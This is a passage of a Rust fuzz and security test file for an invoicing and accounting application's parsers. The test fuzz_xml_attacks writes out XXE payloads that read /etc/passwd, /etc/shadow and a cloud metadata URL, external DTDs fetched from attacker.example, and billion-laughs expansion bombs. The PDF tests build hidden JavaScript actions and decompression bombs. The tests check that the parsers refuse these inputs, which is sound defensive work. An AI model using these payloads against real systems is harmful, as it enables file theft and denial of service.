        // A Peppol delivery in its envelope, and a document mixing VAT categories with a document-level discount.
        let body = UBL.split_once("?>").unwrap().1;
        let sbd = format!(
            "<StandardBusinessDocument xmlns=\"http://www.unece.org/cefact/namespaces/StandardBusinessDocumentHeader\"><StandardBusinessDocumentHeader/>{body}</StandardBusinessDocument>"
        );
        let mixed = UBL.replace(
            "</Invoice>",
            "<cac:AllowanceCharge><cbc:ChargeIndicator>false</cbc:ChargeIndicator><cbc:Amount currencyID=\"USD\">10</cbc:Amount>\
             <cac:TaxCategory><cbc:ID>S</cbc:ID><cbc:Percent>5</cbc:Percent></cac:TaxCategory></cac:AllowanceCharge>\
             <cac:InvoiceLine><cbc:ID>2</cbc:ID><cbc:LineExtensionAmount currencyID=\"USD\">300</cbc:LineExtensionAmount>\
             <cac:Item><cbc:Name>Gold</cbc:Name><cac:ClassifiedTaxCategory><cbc:ID>AE</cbc:ID><cbc:Percent>5</cbc:Percent>\
             </cac:ClassifiedTaxCategory></cac:Item></cac:InvoiceLine></Invoice>",
        );
        // A tax invoice a customer raised for us under self-billing (389, the supplier party is the company).
        let raised = UBL.replace(">380<", ">389<").replace("100111222333003", "100123456700003");
        let aed = mixed.replace(
            "</Invoice>",
            r#"<cac:AdditionalDocumentReference>
            <cbc:DocumentTypeCode>aedtotal-incl-vat</cbc:DocumentTypeCode>
            <cbc:DocumentDescription>77.12</cbc:DocumentDescription></cac:AdditionalDocumentReference></Invoice>"#,
        );
        fuzz("inbound ubl", seeds(&[UBL, &cn, &sbd, &mixed, &raised, &aed]), DICT, nasty_texts(), 3000, ubl_target);
    }

    fn tally_target(b: &[u8]) {
        let text = lossy(b);
        let cutover = time::macros::date!(2026 - 11 - 30);
        if let Some(bundle) = crate::migrate::tally::parse(&text, cutover) {
            let _ = serde_json::to_string(&bundle).unwrap();
        }
    }

    #[test]
    fn fuzz_tally_xml() {
        fuzz("tally xml", seeds(&[TALLY]), DICT, nasty_texts(), 3000, tally_target);
    }

    /// Regressions: amounts and quantities at the edge of `Decimal` in a Tally export.
    #[test]
    fn fuzz_tally_extreme_amounts() {
        let max = "79228162514264337593543950335";
        let tiny = "0.0000000000000000000000000001";
        let cutover = time::macros::date!(2026 - 11 - 30);
        for xml in [
            TALLY.replace("-1500.00", max).replace("<AMOUNT>-105.00", &format!("<AMOUNT>-{max}")),
            TALLY.replace("8 Nos", tiny),
            TALLY
                .replace("<AMOUNT>5.00", &format!("<AMOUNT>{max}"))
                .replace("<AMOUNT>-105.00", &format!("<AMOUNT>-{max}")),
            TALLY.replace("<AMOUNT>-105.00", "<AMOUNT>-5.0000000000000000000000000001"),
            TALLY.replace("<AMOUNT>50.00</AMOUNT>\n  <BILL", &format!("<AMOUNT>{max}</AMOUNT>\n  <BILL")).replace(
                "<BILLTYPE>Agst Ref</BILLTYPE><AMOUNT>50.00",
                &format!("<BILLTYPE>Agst Ref</BILLTYPE><AMOUNT>{max}"),
            ),
        ] {
            let b = crate::migrate::tally::parse(&xml, cutover).expect("still a Tally export");
            let _ = serde_json::to_string(&b).unwrap();
        }
    }

    /// XML attacks on every XML parser: entities are never expanded or fetched (DTDs are refused outright),
    /// nesting and sizes stay bounded, CDATA and namespaces cannot smuggle a different document in.
    #[test]
    fn fuzz_xml_attacks() {
        let invoice_ns = "urn:oasis:names:specification:ubl:schema:xsd:Invoice-2";
        let lol = (1..10).fold(String::from("<!ENTITY lol0 \"lol\">"), |acc, i| {
            acc + &format!("<!ENTITY lol{i} \"{}\">", format!("&lol{};", i - 1).repeat(10))
        });
        let doctype = |subset: &str, body: &str| {
            format!(
                "<?xml version=\"1.0\"?><!DOCTYPE Invoice [{subset}]><Invoice xmlns=\"{invoice_ns}\">{body}</Invoice>"
            )
        };
        let attacks = [
            doctype("<!ENTITY xxe SYSTEM \"file:///etc/passwd\">", "<ID>&xxe;</ID>"),
            doctype("<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">", "<ID>&xxe;</ID>"),
            doctype("<!ENTITY % p SYSTEM \"http://attacker.example/evil.dtd\"> %p;", ""),
            doctype("<!ENTITY % p \"<!ENTITY x SYSTEM 'file:///etc/shadow'>\"> %p;", "&x;"),
            doctype(&lol, "&lol9;"),
            doctype(&format!("<!ENTITY a \"{}\">", "x".repeat(50_000)), &"&a;".repeat(50_000)),
            "<?xml version=\"1.0\"?><!DOCTYPE Invoice SYSTEM \"http://attacker.example/x.dtd\"><Invoice/>".into(),
            format!("<Invoice xmlns=\"{invoice_ns}\">{}{}</Invoice>", "<a>".repeat(200_000), "</a>".repeat(200_000)),
            format!("<Invoice xmlns=\"{invoice_ns}\" a=\"{}\"/>", "x".repeat(1 << 20)),
            format!("<Invoice xmlns=\"{invoice_ns}\">{}</Invoice>", "<a b=\"1\" c=\"2\"/>".repeat(100_000)),
            format!(
                "<Invoice xmlns=\"{invoice_ns}\"><![CDATA[</Invoice><Invoice xmlns=\"{invoice_ns}\"><ID>X</ID>]]></Invoice>"
            ),
            // The UBL namespace on another prefix, and a look-alike namespace: only the real one counts.
            UBL.replace(
                "xmlns:cbc=\"urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2\"",
                "xmlns:cbc=\"urn:evil\"",
            ),
            UBL.replace(
                "urn:oasis:names:specification:ubl:schema:xsd:Invoice-2",
                "urn:oasis:names:specification:ubl:schema:xsd:Invoice-2 ",
            ),
            // A quote in a comment once hid an attribute flood from the attribute cap.
            format!(
                "<Invoice xmlns=\"{invoice_ns}\"><!-- Seller's copy --><a{}/></Invoice>",
                (0..50_000).map(|i| format!(" a{i}=\"1\"")).collect::<String>()
            ),
        ];
        let started = Instant::now();
        for (i, a) in attacks.iter().enumerate() {
            let t = Instant::now();
            let ubl = crate::inbound::parse_ubl(a);
            if i < 7 {
                assert!(ubl.is_err(), "attack {i}: a DTD is refused");
            }
            if let Ok(p) = &ubl {
                assert!(
                    !p.number.contains("root:") && p.number != "X",
                    "attack {i}: nothing smuggled in: {}",
                    p.number
                );
            }
            for f in ["camt053", "ofx", "csv"] {
                let camt = a.replace("Invoice", "Document");
                let r = crate::bank::statement::parse(&camt, f, None);
                if f == "camt053" && i < 7 {
                    assert!(r.is_err(), "attack {i}: CAMT refuses DTDs");
                }
            }
            let tally = crate::migrate::tally::parse(a, time::macros::date!(2026 - 11 - 30));
            if i < 7 {
                assert!(tally.is_none(), "attack {i}: Tally refuses DTDs");
            }
            assert!(t.elapsed() < Duration::from_secs(10), "attack {i} took {:?}", t.elapsed());
        }
        // The namespace look-alikes are not a UBL invoice at all.
        assert!(crate::inbound::parse_ubl(&attacks[12]).is_err());
        assert!(crate::inbound::parse_ubl(&attacks[11]).map(|p| p.supplier.name.is_empty()).unwrap_or(true));
        eprintln!("xml attacks: {} documents x 3 parsers in {:.2?}", attacks.len(), started.elapsed());
    }
}

// ---------------------------------------------------------------------------
// GS1 barcodes, dates and small text parsers
// ---------------------------------------------------------------------------

mod small {
    use super::*;

    const DICT: &[&[u8]] = &[
        b"(01)",
        b"(10)",
        b"(17)",
        b"(21)",
        b"(",
        b")",
        b"\x1d",
        b"]d2",
        b"]C1",
        b"]Q3",
        b"01",
        b"17",
        b"10",
        b"21",
        b"00",
        b"991231",
        b"260000",
        b"\xc3\xa9",
        b"09506000134352",
    ];

    #[test]
    fn fuzz_gs1() {
        let s = seeds(&[
            "(01)09506000134352(17)261231(10)LOT-7(21)SN1",
            "]d20109506000134352172612001012345\x1d21XYZ",
            "0109506000134352",
            "]C1010950600013435217991200",
        ]);
        fuzz("gs1", s, DICT, nasty_texts(), 5000, |b| {
            if let Some(g) = crate::lots::parse_gs1(&lossy(b)) {
                assert!(g.gtin.as_deref().is_some_and(|t| t.len() == 14));
                assert!(g.lot.as_deref().is_none_or(|l| l.len() <= 20));
            }
        });
    }

    #[test]
    fn fuzz_dates_and_identifiers() {
        fuzz(
            "dates and identifiers",
            seeds(&[
                "2026-12-01",
                "12:30",
                "AE070331234567890123456",
                "100111222333003",
                "0088:5790000435951",
                "1,000.01",
                "1,00",
                "1.0,1",
                "AED 100",
                "999.999",
                "3 seats",
                "10%",
                "1e5",
                "-0.5",
                "١٢٣",
            ]),
            DICT,
            nasty_texts(),
            5000,
            |b| {
                let s = lossy(b);
                // Peppol participant ids and code lists (customers' records, PINT AE).
                let _ = crate::pint_ae::participant_ok(&s);
                let _ = crate::validate::is_unit(&s);
                let _ = crate::validate::is_country(&s);
                let _ = crate::validate::parse_date(&s);
                let _ = crate::attendance::calc::parse_time(&s);
                let _ = crate::validate::is_iban(&s);
                let _ = crate::validate::is_trn(&s);
                let _ = crate::validate::is_email(&s);
                let _ = crate::validate::is_phone(&s);
                let _ = crate::validate::compact_upper(&s);
                let _ = crate::bank::statement::date(&s, "dmy");
                let _ = crate::bank::statement::amount(&s, true);
                let _ = crate::bank::statement::amount(&s, false);
                if let Some(amount) = crate::agent::payment_amount(&s) {
                    assert!(amount.normalize().scale() <= 2);
                }
                // A tool's line amount is a plain number or refused, never another reading of the text.
                match crate::agent::tool_decimal(&serde_json::json!({ "n": s }), "n", "n") {
                    Ok(Some(n)) => assert!(
                        !n.is_sign_negative() && s.trim().bytes().all(|c| c.is_ascii_digit() || c == b',' || c == b'.')
                    ),
                    Ok(None) => assert!(s.trim().is_empty()),
                    Err(_) => {}
                }
                let _ = crate::suppliers::is_bic(&s);
            },
        );
    }
}

// ---------------------------------------------------------------------------
// Files: type sniffing, PDF active content, data URLs, polyglots
// ---------------------------------------------------------------------------

mod files {
    use super::*;
    use std::io::Write;

    pub(super) const PDF: &[u8] = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n\
        2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n\
        3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n\
        trailer\n<< /Root 1 0 R >>\n%%EOF\n";

    /// A zip with the given (name, data) entries, written by the zip crate.
    pub(super) fn zip(entries: &[(&str, &[u8])], deflate: bool) -> Vec<u8> {
        let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let method = if deflate { zip::CompressionMethod::Deflated } else { zip::CompressionMethod::Stored };
        for (name, data) in entries {
            let opts: zip::write::FileOptions<'_, '_, ()> =
                zip::write::FileOptions::default().compression_method(method);
            w.start_file(*name, opts).unwrap();
            w.write_all(data).unwrap();
        }
        w.finish().unwrap().into_inner()
    }

    /// A FlateDecode stream object holding `body` (an object stream when `objstm`).
    pub(super) fn flate_object(n: u32, body: &[u8], objstm: bool) -> Vec<u8> {
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        z.write_all(body).unwrap();
        let data = z.finish().unwrap();
        let kind = if objstm { "/Type /ObjStm /N 1 /First 4 " } else { "" };
        let mut out =
            format!("{n} 0 obj\n<< {kind}/Filter /FlateDecode /Length {} >>\nstream\n", data.len()).into_bytes();
        out.extend_from_slice(&data);
        out.extend_from_slice(b"\nendstream\nendobj\n");
        out
    }

    pub(super) fn with_objects(objects: &[Vec<u8>]) -> Vec<u8> {
        let mut pdf = PDF[..PDF.len() - b"trailer\n<< /Root 1 0 R >>\n%%EOF\n".len()].to_vec();
        for o in objects {
            pdf.extend_from_slice(o);
        }
        pdf.extend_from_slice(b"trailer\n<< /Root 1 0 R >>\n%%EOF\n");
        pdf
    }

    const DICT: &[&[u8]] = &[
        b"/JavaScript",
        b"/JS",
        b"/Launch",
        b"/EmbeddedFile",
        b"/EmbeddedFiles",
        b"/RichMedia",
        b"/XFA",
        b"/J#61vaScript",
        b"/#4A#53",
        b"/OpenAction",
        b"/AA",
        b"/ObjStm",
        b"/Encrypt",
        b"stream\n",
        b"\nendstream",
        b"/FlateDecode",
        b"<<",
        b">>",
        b"obj",
        b"endobj",
        b"%PDF-1.7",
        b"PK\x03\x04",
        b"\x89PNG\r\n\x1a\n",
        b"\xff\xd8\xff",
        b"RIFF\0\0\0\0WEBP",
        b"word/document.xml",
        b"xl/vbaProject.bin",
        b"[Content_Types].xml",
    ];

    fn pdf_target(b: &[u8]) {
        let _ = crate::recruit::pdf_active(b);
        let _ = crate::pdf::embeddable(b);
    }

    /// An object stream of `body`, its dictionary ending in `dict` and its data after `stream` and `eol`.
    fn objstm(body: &[u8], dict: &str, eol: &str) -> Vec<u8> {
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        z.write_all(body).unwrap();
        let data = z.finish().unwrap();
        let mut out = format!(
            "4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode {dict} /Length {} >>\nstream{eol}",
            data.len()
        )
        .into_bytes();
        out.extend_from_slice(&data);
        out.extend_from_slice(b"\nendstream\nendobj\n");
        with_objects(&[out])
    }

    fn zlib(data: &[u8]) -> Vec<u8> {
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        z.write_all(data).unwrap();
        z.finish().unwrap()
    }

    /// Stream object 4 with `dict` and `data` as given, after the other objects.
    fn stream_object(objects: &[&[u8]], dict: &str, data: &[u8]) -> Vec<u8> {
        let mut o = format!("4 0 obj\n<< {dict} /Length {} >>\nstream\n", data.len()).into_bytes();
        o.extend_from_slice(data);
        o.extend_from_slice(b"\nendstream\nendobj\n");
        with_objects(&[objects.concat(), o])
    }

    /// Object stream 4 of `body` in zlib under `dict`, its filter given by object 5 (`/FlateDecode`) after it, or
    /// after an unmatched `[` when `dict` names the filter itself: what the dictionary reading once missed.
    fn hidden_objstm(body: &[u8]) -> Vec<Vec<u8>> {
        let after = |dict: &str| {
            let mut p = stream_object(&[], dict, &zlib(body));
            let at = p.windows(7).rposition(|w| w == b"trailer").unwrap();
            p.splice(at..at, b"5 0 obj\n/FlateDecode\nendobj\n".iter().copied());
            p
        };
        vec![
            stream_object(&[b"9 0 obj\n[ 1 2\nendobj\n"], "/N 1 /First 4 /Filter /FlateDecode", &zlib(body)),
            after("/Type /ObjStm /N 1 /First 4 /Filter %x\n 5 0 R"),
            after("/Type /ObjStm /N 1 /First 4 /Filter\x00[5 0 R]"),
            after("/Type /ObjStm /N 1 /First 4 /Filter [/Fl %x\n 5 0 R]"),
            after("/Type /ObjStm /N 1 /First 4 /F %x\n 5 0 R"),
            after("/Type /ObjStm /N 1 /First 4 /F\x00 5 0 R"),
            // A name that is a value (`/X /Filter`) once swallowed the key after it.
            stream_object(&[], "/X /Filter /N 1 /First 4 /Filter /FlateDecode", &zlib(body)),
            after("/Type /ObjStm /N 1 /First 4 /X /Filter /Filter 5 0 R"),
            after("/Type /ObjStm /N 1 /First 4 /X /Filter /F 5 0 R"),
        ]
    }

    /// A stream (an object stream when `objstm`) of `body` in zlib, then in ASCIIHex (`hex`) or ASCII85 broken
    /// into lines, under abbreviated or full filter names.
    fn ascii_flate(body: &[u8], objstm: bool, hex: bool) -> Vec<u8> {
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        z.write_all(body).unwrap();
        let data = z.finish().unwrap();
        let (filter, mut text) = if hex {
            ("[/AHx /Fl]", data.iter().map(|b| format!("{b:02X}")).collect::<String>())
        } else {
            let group = |c: &[u8]| {
                let mut v = u32::from_be_bytes([c, &[0; 4][c.len()..]].concat().try_into().unwrap());
                let mut g = [0u8; 5];
                for x in g.iter_mut().rev() {
                    *x = (v % 85) as u8 + b'!';
                    v /= 85;
                }
                String::from_utf8(g[..=c.len()].to_vec()).unwrap()
            };
            ("[/ASCII85Decode /FlateDecode]", data.chunks(4).map(group).collect::<Vec<_>>().join("\n"))
        };
        text.push_str(if hex { ">" } else { "~>" });
        let kind = if objstm { "/Type /ObjStm /N 1 /First 4 " } else { "" };
        let o = format!(
            "4 0 obj\n<< {kind}/Filter {filter} /Length {} >>\nstream\n{text}\nendstream\nendobj\n",
            text.len()
        );
        with_objects(&[o.into_bytes()])
    }

    /// The PDF reader's guard (`pdf::embeddable`) counts nesting as the reader does: not by brackets inside
    /// strings or comments, and inside object streams however their dictionary is written; a Flate stream that
    /// does not inflate is refused rather than counted as nothing.
    #[test]
    fn fuzz_pdf_reader_guard() {
        use crate::pdf::embeddable;
        let deep = |n: usize| format!("{}{}", "[".repeat(n), "]".repeat(n));
        let obj = |body: &str| with_objects(&[format!("4 0 obj\n<< /Deep {body} >>\nendobj\n").into_bytes()]);
        let nested = format!("5 0 {}", deep(100));
        let o = "[".repeat(50);
        let c = "]".repeat(50);
        let refused = [
            obj(&deep(100)),
            // Closing brackets in a string, an escaped string, a hexadecimal string or a comment close nothing.
            obj(&format!("{o}({c}){o}{c}{c}")),
            obj(&format!("{o}(\\({c}){o}{c}{c}")),
            obj(&format!("{o}(a\\){c}){o}{c}{c}")),
            obj(&format!("{o}<{c}>{o}{c}{c}")),
            obj(&format!("{o}%{c}\n{o}{c}{c}")),
            // Opening brackets in a comment or a string an offset may send the reader into.
            with_objects(&[format!("% 9 0 obj {}\n", "[".repeat(100)).into_bytes()]),
            with_objects(&[format!("4 0 obj\n<< /T ({}) >>\nendobj\n", "<<".repeat(100)).into_bytes()]),
            // The object stream's dictionary behind #-escapes, a `%obj` comment, `(stream)` or `%stream `.
            {
                let mut p = objstm(nested.as_bytes(), "", "\n");
                let at = p.windows(7).position(|w| w == b"/ObjStm").unwrap();
                p.splice(at..at + 7, b"/Obj#53tm".iter().copied());
                let at = p.windows(12).position(|w| w == b"/FlateDecode").unwrap();
                p.splice(at..at + 12, b"/Fl#61teDecode".iter().copied());
                p
            },
            objstm(nested.as_bytes(), "%obj\n", "\n"),
            objstm(nested.as_bytes(), "(stream)", "\n"),
            objstm(nested.as_bytes(), "%stream \n", "\n"),
            // `stream` and a lone CR; the rest of the keyword's line skipped (as browsers do).
            objstm(nested.as_bytes(), "", "\r"),
            objstm(nested.as_bytes(), "", " x\r\n"),
            // Object streams the check cannot read: uncompressed, another filter, a predictor, a stream inside.
            with_objects(&[format!(
                "4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Length 9 >>\nstream\n{nested}\nendstream\nendobj\n"
            )
            .into_bytes()]),
            objstm(b"5 0 << >>", "/DecodeParms << /Predictor 12 >>", "\n"),
            objstm(format!("5 0 stream\n{}", deep(100)).as_bytes(), "", "\n"),
            // A Flate stream that does not inflate here.
            with_objects(&[
                b"4 0 obj\n<< /Filter /FlateDecode /Length 8 >>\nstream\nnot zlib\nendstream\nendobj\n".to_vec()
            ]),
            // Behind ASCII85 or ASCIIHex: the nesting is still counted; malformed text or Flate is refused.
            ascii_flate(nested.as_bytes(), true, false),
            ascii_flate(nested.as_bytes(), true, true),
            with_objects(&[
                b"4 0 obj\n<< /Filter [/A85 /Fl] /Length 9 >>\nstream\n9jqo^ v~>\nendstream\nendobj\n".to_vec()
            ]),
            with_objects(&[
                b"4 0 obj\n<< /Filter [/AHx /Fl] /Length 5 >>\nstream\n78 9G>\nendstream\nendobj\n".to_vec()
            ]),
            ascii_flate(b"", false, false).iter().map(|&c| if c == b'~' { b'v' } else { c }).collect(),
            {
                let p = ascii_flate(b"x", false, true);
                let at = p.windows(4).position(|w| w == b"789C").unwrap();
                [&p[..at], b"0000", &p[at + 4..]].concat()
            },
            // Flate twice (the reader applies every filter); an object stream by `/N` and `/First` alone.
            stream_object(
                &[],
                "/Type /ObjStm /N 1 /First 4 /Filter [/FlateDecode /FlateDecode]",
                &zlib(&zlib(nested.as_bytes())),
            ),
            stream_object(&[], "/N 1 /First 4 /Filter [/Fl /Fl]", &zlib(&zlib(nested.as_bytes()))),
            stream_object(&[], "/N 1 /First 4 /Filter /FlateDecode", &zlib(nested.as_bytes())),
            // Filters by reference, under `/F`, or more than four.
            stream_object(&[b"5 0 obj\n/FlateDecode\nendobj\n"], "/Filter 5 0 R", &zlib(b"q Q")),
            stream_object(&[b"5 0 obj\n/FlateDecode\nendobj\n"], "/Filter [5 0 R]", &zlib(b"q Q")),
            stream_object(&[b"5 0 obj\n/FlateDecode\nendobj\n"], "/Filter [/FlateDecode 5 0 R]", &zlib(&zlib(b"q Q"))),
            stream_object(&[b"5 0 obj\n/FlateDecode\nendobj\n"], "/F 5 0 R", &zlib(b"q Q")),
            stream_object(&[], "/F /FlateDecode", &zlib(b"q Q")),
            stream_object(&[], "/Filter [/AHx /AHx /AHx /AHx /AHx]", b"30>"),
            {
                let mut p = stream_object(&[], "/X /Filter /Filter 5 0 R", &zlib(b"q Q"));
                let at = p.windows(7).rposition(|w| w == b"trailer").unwrap();
                p.splice(at..at, b"5 0 obj\n/FlateDecode\nendobj\n".iter().copied());
                p
            },
        ]
        .into_iter()
        // Nesting behind an unmatched `[`, or a filter given by reference after a comment or NUL.
        .chain(hidden_objstm(nested.as_bytes()))
        .collect::<Vec<_>>();
        let passed: Vec<usize> = (0..refused.len()).filter(|i| embeddable(&refused[*i])).collect();
        assert!(passed.is_empty(), "these should be refused: {passed:?}");
        // A Flate bomb behind `stream` and a lone CR.
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::best());
        for _ in 0..65 {
            z.write_all(&[0; 1 << 20]).unwrap();
        }
        let mut bomb = b"4 0 obj\n<< /Filter /FlateDecode >>\nstream\r".to_vec();
        bomb.extend_from_slice(&z.finish().unwrap());
        bomb.extend_from_slice(b"\nendstream\nendobj\n");
        let hex: String =
            bomb[bomb.iter().position(|c| *c == b'\r').unwrap() + 1..].iter().map(|b| format!("{b:02x}")).collect();
        let hex = format!("4 0 obj\n<< /Filter [/ASCIIHexDecode /FlateDecode] >>\nstream\n{hex}>\nendstream\nendobj\n");
        assert!(!embeddable(&with_objects(&[bomb])), "a bomb behind stream and CR");
        assert!(!embeddable(&with_objects(&[hex.into_bytes()])), "a bomb behind ASCIIHex");
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::best());
        for _ in 0..65 {
            z.write_all(&[0; 1 << 20]).unwrap();
        }
        let twice = zlib(&z.finish().unwrap());
        assert!(!embeddable(&stream_object(&[], "/Filter [/FlateDecode /FlateDecode]", &twice)), "a bomb inside Flate");
        let benign = [
            PDF.to_vec(),
            obj(&deep(20)),
            with_objects(&[b"4 0 obj\n<< /Title (See [1] and <<2>>, or \\(3\\]) /Subject <5B5B> >>\nendobj\n%\xe2\xe3\xcf\xd3 ]]\n".to_vec()]),
            objstm(b"5 0 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>", "", "\r\n"),
            objstm(b"5 0 << /Kids [[1 2] [3 4]] >>", "", "\r"),
            with_objects(&[flate_object(4, b"BT /F1 12 Tf ([[[[ is text) Tj ET", false)]),
            ascii_flate(b"BT /F1 12 Tf (Hello) Tj ET", false, false),
            ascii_flate(b"BT /F1 12 Tf (Hello) Tj ET", false, true),
            ascii_flate(b"5 0 << /Kids [[1 2] [3 4]] >>", true, false),
            ascii_flate(b"5 0 << /Kids [[1 2] [3 4]] >>", true, true),
            {
                // Without the `>`, as some writers leave it out.
                let p = ascii_flate(b"BT /F1 12 Tf (Hello) Tj ET", false, true);
                let at = p.windows(11).position(|w| w == b">\nendstream").unwrap();
                [&p[..at], &p[at + 1..]].concat()
            },
            stream_object(&[], "/Filter [/FlateDecode /Fl]", &zlib(&zlib(b"BT /F1 12 Tf (Hello) Tj ET"))),
            // Comments and NUL between a key and its value, and an unmatched `[` before a stream.
            stream_object(&[], "/Filter %c\n /FlateDecode", &zlib(b"q Q")),
            // Names that are values are no keys: `/F` here filters nothing, `/First` makes no object stream.
            stream_object(&[], "/X /F /Filter /FlateDecode", &zlib(b"q Q")),
            stream_object(&[], "/Sub /First /N 1 /Filter /FlateDecode", &zlib(format!("{} re", "[".repeat(100)).as_bytes())),
            stream_object(&[b"9 0 obj\n[ 1\nendobj\n"], "/Filter\x00[/FlateDecode %c\n]", &zlib(b"q Q")),
            // `/Fl` and `/N` in stream data are no dictionary; a signature's `/Filter`, a thread's `/F` (its first
            // bead), an outline's `/First` and an appearance's `/N` are none of a stream's.
            stream_object(&[], "", b"BI /W 1 /H 1 /F /Fl /N 1 /First 2 ID x EI /Fl \n"),
            stream_object(
                &[
                    b"5 0 obj\n<< /Type /Sig /Filter /Adobe.PPKLite /Contents <00> /Prop_Build << /Filter << /Name /PPKLite >> >> >>\nendobj\n",
                    b"6 0 obj\n<< /Type /Thread /F 7 0 R >>\nendobj\n",
                    b"8 0 obj\n<< /Type /Outlines /First 9 0 R >>\nendobj\n",
                    b"10 0 obj\n<< /Type /Annot /F 4 /AP << /N 11 0 R >> >>\nendobj\n",
                ],
                "/Filter /FlateDecode",
                &zlib(format!("{} 0 0 1 re f", "[".repeat(100)).as_bytes()),
            ),
        ];
        let refused: Vec<usize> = (0..benign.len()).filter(|i| !embeddable(&benign[*i])).collect();
        assert!(refused.is_empty(), "benign PDFs refused: {refused:?}");
    }

    #[test]
    fn fuzz_pdf_active() {
        let js = flate_object(4, b"4 0 << /S /JavaScript /JS (app.alert(1)) >>", true);
        let s = vec![
            PDF.to_vec(),
            with_objects(&[js]),
            with_objects(&[flate_object(5, &[b'q'; 4096], false)]),
            with_objects(&[b"6 0 obj\n<< /OpenAction << /S /J#61vaScript >> >>\nendobj\n".to_vec()]),
        ];
        let mut corpus = nasty_texts();
        corpus.push(with_objects(&[
            b"7 0 obj\n<< /Type /ObjStm /Filter /FlateDecode /Length 9999999 >>\nstream\n".to_vec()
        ]));
        let js = b"5 0 << /S /JavaScript /JS (app.alert(1)) >>";
        for (dict, eol) in [("%obj\n", "\n"), ("(stream)", "\n"), ("%stream \n", "\n"), ("", "\r"), ("", " x\n")] {
            corpus.push(objstm(js, dict, eol));
        }
        corpus
            .push(with_objects(&[format!("4 0 obj\n<< (a\\) {} (b) % (\n>>\nendobj\n", "[".repeat(100)).into_bytes()]));
        corpus.extend(hidden_objstm(js));
        fuzz("pdf active content", s, DICT, corpus, 3000, pdf_target);
    }

    fn sniff_target(b: &[u8]) {
        for name in ["a.pdf", "a.docx", "a.xlsx", "a.pptx", "a.csv", "a.txt", "a", "a.svg", "a.docm", "../../a.xlsx"] {
            if let Ok((_, mime)) = crate::files::check_file(b.to_vec(), name) {
                assert!(
                    crate::files::previewable(mime) || mime.contains("officedocument") || mime.starts_with("text/")
                );
            }
        }
    }

    #[test]
    fn fuzz_file_sniff() {
        let docx = zip(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w:document/>")], true);
        let xlsx = zip(&[("[Content_Types].xml", b"<Types/>"), ("xl/workbook.xml", b"<workbook/>")], false);
        let s = vec![PDF.to_vec(), docx, xlsx, b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec(), b"a,b\n1,2\n".to_vec()];
        fuzz("file sniffing", s, DICT, nasty_texts(), 2000, sniff_target);
    }

    #[test]
    fn fuzz_data_urls() {
        use base64::Engine;
        let b64 = |b: &[u8]| base64::engine::general_purpose::STANDARD.encode(b);
        let s = vec![
            format!("data:application/pdf;base64,{}", b64(PDF)).into_bytes(),
            format!("data:image/png;base64,{}", b64(b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR")).into_bytes(),
            format!("data:audio/webm;base64,{}", b64(&[0x1A, 0x45, 0xDF, 0xA3, 1, 2, 3])).into_bytes(),
        ];
        const D: &[&[u8]] = &[b"data:", b";base64,", b"=", b"==", b"+/", b"-_", b"%", b"AAAA"];
        fuzz("data urls", s, D, nasty_texts(), 3000, |b| {
            let s = lossy(b);
            let _ = crate::expenses::parse_file(&s);
            let _ = crate::recruit::parse_cv(&s);
            let _ = crate::voice::parse_audio(&s);
            let _ = crate::voice::sniff_audio(b);
            let mut e = crate::validate::Errors::default();
            let _ = crate::company::parse_logo(&s, &mut e);
        });
    }

    /// Photos of pages (any image a client sends) into one PDF (`documents` upload with `pages`): refused or a PDF.
    #[test]
    fn fuzz_scan_pages() {
        let png = crate::pdf::tests_png(3, 2);
        let jpeg = b"\xFF\xD8\xFF\xE0\0\x10JFIF\0\x01\x01\0\0\x01\0\x01\0\0\xFF\xD9".to_vec();
        let webp = b"RIFF\x1a\0\0\0WEBPVP8L\x0d\0\0\0\x2f\0\0\0\x10\x07\x10\x11\x11\x88\x88\xfe\x07\0".to_vec();
        const D: &[&[u8]] =
            &[b"IHDR", b"IDAT", b"IEND", b"\xFF\xD8\xFF", b"\xFF\xC0", b"VP8 ", b"VP8L", b"\xFF\xFF\xFF\xFF"];
        fuzz("scan pages", vec![png, jpeg, webp], D, nasty_texts(), 600, |b| {
            let Some(mime) = crate::expenses::file_type(b).filter(|m| m.starts_with("image/")) else { return };
            if let Ok(pdf) = crate::pdf::scan("scan", &[(b.to_vec(), mime), (b.to_vec(), mime)]) {
                assert!(pdf.starts_with(b"%PDF-"));
            }
        });
    }

    /// The audit trail's filters (`GET /audit`, `/audit/export`, `/audit/amendments`): refused or parsed, never a panic.
    #[test]
    fn fuzz_audit_filters() {
        let seeds = vec![b"2026-01-01|2026-02-28|0190f1d2-0000-7000-8000-000000000001|invoice.|500|1234".to_vec()];
        fuzz("audit filters", seeds, &[b"|", b"-", b".", b"9999", b"0000", b"%"], nasty_texts(), 2000, |b| {
            let s = lossy(b);
            let mut parts = s.split('|').map(|p| Some(p.to_string()));
            let mut next = || parts.next().flatten();
            let q = crate::team::AuditQuery {
                from: next(),
                to: next(),
                user_id: next(),
                action: next(),
                limit: next().and_then(|l| l.parse().ok()),
                before: next(),
                ..Default::default()
            };
            if let Ok(f) = q.filter() {
                assert!((1..=500).contains(&f.limit) && f.from.zip(f.to).is_none_or(|(a, b)| a < b));
            }
        });
    }

    /// DBSC proofs (B163): whatever a browser or an attacker sends as `Secure-Session-Response`, the parser answers
    /// without panicking, and nothing but a proof signed by the key accepts.
    #[test]
    fn fuzz_dbsc_proofs() {
        use p256::ecdsa::signature::Signer;
